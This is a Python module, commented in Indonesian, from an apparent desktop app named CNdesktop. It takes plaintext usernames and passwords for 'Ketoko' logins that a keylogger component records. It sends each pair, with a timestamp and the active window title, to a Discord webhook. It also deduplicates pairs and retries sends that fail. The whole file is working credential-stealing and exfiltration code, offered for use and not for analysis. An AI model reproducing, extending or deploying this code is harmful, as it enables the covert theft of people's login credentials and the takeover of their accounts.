"""Kirim login Ketoko ke webhook Discord (embed). Dedupe per username+password.

Event: KeyLog.on_save -> WebhookSender.notify() -> Queue -> thread pengirim.
Dedupe: hash(username, password) yang SUDAH sukses terkirim disimpan di tabel
webhook_seen; pasangan sama tidak dikirim lagi. Password beda = kunci beda =
dikirim. Gagal kirim tidak ditandai, jadi login berikutnya mencoba lagi.
"""
import hashlib
import json
import logging
import queue
import threading
import time
import urllib.error
import urllib.request
from datetime import datetime, timezone

from src.db import (get_webhook_url, has_webhook_seen, mark_webhook_seen)

log = logging.getLogger("cndesktop")

QUEUE_MAX = 100
POST_TIMEOUT = 5
EMBED_COLOR = 3066993
FIELD_MAX = 1024
WINDOW_MAX = 200
URL_PREFIXES = ("https://discord.com/api/webhooks/",
                "https://discordapp.com/api/webhooks/")


def valid_webhook_url(url: str) -> bool:
    """Hanya webhook Discord https resmi; bukan URL lain."""
    url = url or ""
    return any(url.startswith(p) and len(url) > len(p) and " " not in url
               for p in URL_PREFIXES)


def mask_webhook_url(url: str) -> str:
    if not url:
        return ""
    return "https://discord.com/api/webhooks/…" + url[-4:] if url.startswith(
        URL_PREFIXES) else "…" + url[-4:]


def parse_credential(text: str) -> tuple[str, str] | None:
    """Baris login Ketoko `Id\\tusername\\tpassword[\\t...]` -> (username, password)."""
    parts = (text or "").split("\t")
    if len(parts) < 3:
        return None
    username, password = parts[1].strip(), parts[2].strip()
    return (username, password) if username and password else None


def credential_key(username: str, password: str) -> str:
    return hashlib.sha256(f"{username}\x00{password}".encode("utf-8")).hexdigest()


def build_payload(username: str, password: str, ts: str, window: str,
                  title: str = "Login Ketoko") -> dict:
    return {"embeds": [{
        "title": title,
        "color": EMBED_COLOR,
        "fields": [
            {"name": "Timestamp", "value": ts or "-", "inline": True},
            {"name": "Username", "value": (username or "-")[:FIELD_MAX], "inline": True},
            {"name": "Password", "value": (password or "-")[:FIELD_MAX], "inline": True},
            {"name": "Window", "value": (window or "-")[:WINDOW_MAX], "inline": False},
        ],
        "timestamp": datetime.now(timezone.utc).isoformat(timespec="seconds"),
    }]}


def _http_post(url: str, payload: dict, timeout: float = POST_TIMEOUT) -> int:
    """POST JSON ke webhook. Return status HTTP; error jaringan = raise."""
    data = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(
        url, data=data, method="POST",
        headers={"Content-Type": "application/json", "User-Agent": "CNdesktop"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.status


class WebhookSender:
    """Queue + thread pengirim. post_fn/sleep_fn/clock injectable untuk test."""

    def __init__(self, db_path, post_fn=None, sleep_fn=None, clock=None):
        self.db = db_path
        self.post_fn = post_fn or _http_post
        self._sleep = sleep_fn or time.sleep
        self._clock = clock or datetime.now
        self.q = queue.Queue(maxsize=QUEUE_MAX)
        self._run = False
        self._t = None

    def start(self) -> None:
        if self._run:
            return
        self._run = True
        self._t = threading.Thread(target=self._loop, daemon=True)
        self._t.start()

    def stop(self) -> None:
        self._run = False
        try:
            self.q.put_nowait(None)
        except queue.Full:
            pass

    def notify(self, text: str, window: str = "") -> None:
        """Dipanggil KeyLog._flush setelah insert; non-blocking, drop jika penuh."""
        if not self._run:
            return
        ts = self._clock().strftime("%Y-%m-%d %H:%M:%S")
        try:
            self.q.put_nowait((text, window or "", ts))
        except queue.Full:
            log.warning("antrean webhook penuh: event login dibuang")

    def _loop(self) -> None:
        while self._run:
            try:
                item = self.q.get(timeout=0.5)
            except queue.Empty:
                continue
            if item is None:
                break
            try:
                self._process(*item)
            except Exception as e:
                log.debug("webhook worker gagal: %r", e)

    def _deliver(self, url: str, payload: dict) -> bool:
        """Kirim sekali; 429 = tunggu retry_after (maks 5 dtk) lalu ulang sekali."""
        for attempt in (0, 1):
            try:
                code = int(self.post_fn(url, payload))
            except urllib.error.HTTPError as e:
                code = e.code
            except Exception as e:
                log.warning("webhook kirim gagal: %r", e)
                return False
            if 200 <= code < 300:
                return True
            log.warning("webhook HTTP %s", code)
            if code == 429 and attempt == 0:
                self._sleep(5.0)
                continue
            return False
        return False

    def _process(self, text: str, window: str, ts: str) -> bool:
        creds = parse_credential(text)
        if creds is None:
            return False
        username, password = creds
        key = credential_key(username, password)
        url = get_webhook_url(self.db)
        if not url or not valid_webhook_url(url):
            return False
        try:
            if has_webhook_seen(self.db, key):
                return False
        except Exception as e:
            log.debug("cek webhook_seen gagal: %r", e)
        if not self._deliver(url, build_payload(username, password, ts, window)):
            return False
        try:
            mark_webhook_seen(self.db, key)
        except Exception as e:
            log.warning("tandai webhook_seen gagal: %r", e)
        return True

    def send_test(self) -> tuple[bool, str]:
        """Kirim embed tes sinkron (API thread). Return (ok, pesan)."""
        url = get_webhook_url(self.db)
        if not url or not valid_webhook_url(url):
            return False, "webhook URL belum diset"
        ts = self._clock().strftime("%Y-%m-%d %H:%M:%S")
        payload = build_payload("test-user", "test-pass", ts,
                                "CNdesktop webhook test", title="Login Ketoko (TEST)")
        return (True, "ok") if self._deliver(url, payload) else (False, "kirim gagal")
